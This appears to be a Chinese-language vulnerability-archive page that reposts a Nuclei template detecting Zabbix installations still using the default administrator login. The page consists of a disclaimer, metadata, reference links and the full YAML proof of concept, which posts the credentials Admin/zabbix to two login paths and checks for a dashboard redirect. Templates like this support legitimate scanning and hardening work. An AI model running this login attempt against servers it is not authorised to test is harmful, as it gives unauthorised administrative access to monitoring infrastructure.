---
title: 'zabbix-default-login: Zabbix Default Login'
cve: ''
severity: 高危
type: ''
vendor: zabbix
product: Zabbix
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/zabbix/zabbix-default-login.yaml
biupoc_url: https://poc.biu.life/ti/2GPAoDAXgkpSSndjLKd5pspsHqx3hg8KiC1iKm6hK52_8TbVqmUairJ28ASmgqfgfvKLnROQRc0
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/zabbix/zabbix-default-login.yaml
- https://www.zabbix.com/documentation/current/en/manual/quickstart/login
- https://www.zabbix.com/documentation/current/en/manual/appliance
- https://www.zabbix.com/forum/zabbix-help/487720-zabbix-appliance-default-login
- https://serverfault.com/questions/764694/what-is-the-default-root-password-for-zabbix-appliance-3-0
- https://www.tenable.com/plugins/nessus/70838
- https://www.zabbix.com/documentation/current/en/manual/installation/frontend
- https://github.com/zabbix/zabbix-docker/issues/422
- https://www.zabbix.com/forum/zabbix-help/19008-default-zabbix-password-for-the-virtual-machine
- https://docs.escape.tech/documentation/reference/vulnerabilities/zabbix_default_login/
- https://bestmonitoringtools.com/how-to-install-zabbix-server-on-debian/
- https://www.rapid7.com/db/modules/auxiliary/scanner/http/zabbix_login/
---

# zabbix-default-login: Zabbix Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2GPAoDAXgkpSSndjLKd5pspsHqx3hg8KiC1iKm6hK52_8TbVqmUairJ28ASmgqfgfvKLnROQRc0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Zabbix
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Zabbix default admin credentials were discovered.

## PoC

```yaml
id: zabbix-default-login

info:
  name: Zabbix Default Login
  author: pdteam
  severity: high
  description: Zabbix default admin credentials were discovered.
  reference:
    - https://openbaton.github.io/documentation/zabbix-server-configuration-3.0/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 2
  tags: zabbix,default-login,vuln

http:
  - raw:
      - |
        POST {{path}} HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8
        X-Requested-With: XMLHttpRequest

        name={{username}}&password={{password}}&autologin=1&enter=Sign+in

    payloads:
      path:
        - /index.php
        - /zabbix/index.php
      username:
        - Admin
      password:
        - zabbix
    attack: clusterbomb

    matchers-condition: and
    matchers:
      - type: word
        part: header
        words:
          - "zabbix.php?action=dashboard.view"

      - type: status
        status:
          - 302
# digest: 4b0a00483046022100897977d0df9e94f9121482f592f280dacc36fa03722732abcd3bbf504969fc7b022100d378b9567f88a02a630dbb8a6536f25d1cd7262cfc8934df4bff978e45027d9d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_zabbix-default-login-zabbix-default-login.yaml`](../../pocs/2025/2025_zabbix-default-login-zabbix-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/zabbix/zabbix-default-login.yaml
- https://www.zabbix.com/documentation/current/en/manual/quickstart/login
- https://www.zabbix.com/documentation/current/en/manual/appliance
- https://www.zabbix.com/forum/zabbix-help/487720-zabbix-appliance-default-login
- https://serverfault.com/questions/764694/what-is-the-default-root-password-for-zabbix-appliance-3-0
- https://www.tenable.com/plugins/nessus/70838
- https://www.zabbix.com/documentation/current/en/manual/installation/frontend
- https://github.com/zabbix/zabbix-docker/issues/422
- https://www.zabbix.com/forum/zabbix-help/19008-default-zabbix-password-for-the-virtual-machine
- https://docs.escape.tech/documentation/reference/vulnerabilities/zabbix_default_login/
- https://bestmonitoringtools.com/how-to-install-zabbix-server-on-debian/
- https://www.rapid7.com/db/modules/auxiliary/scanner/http/zabbix_login/
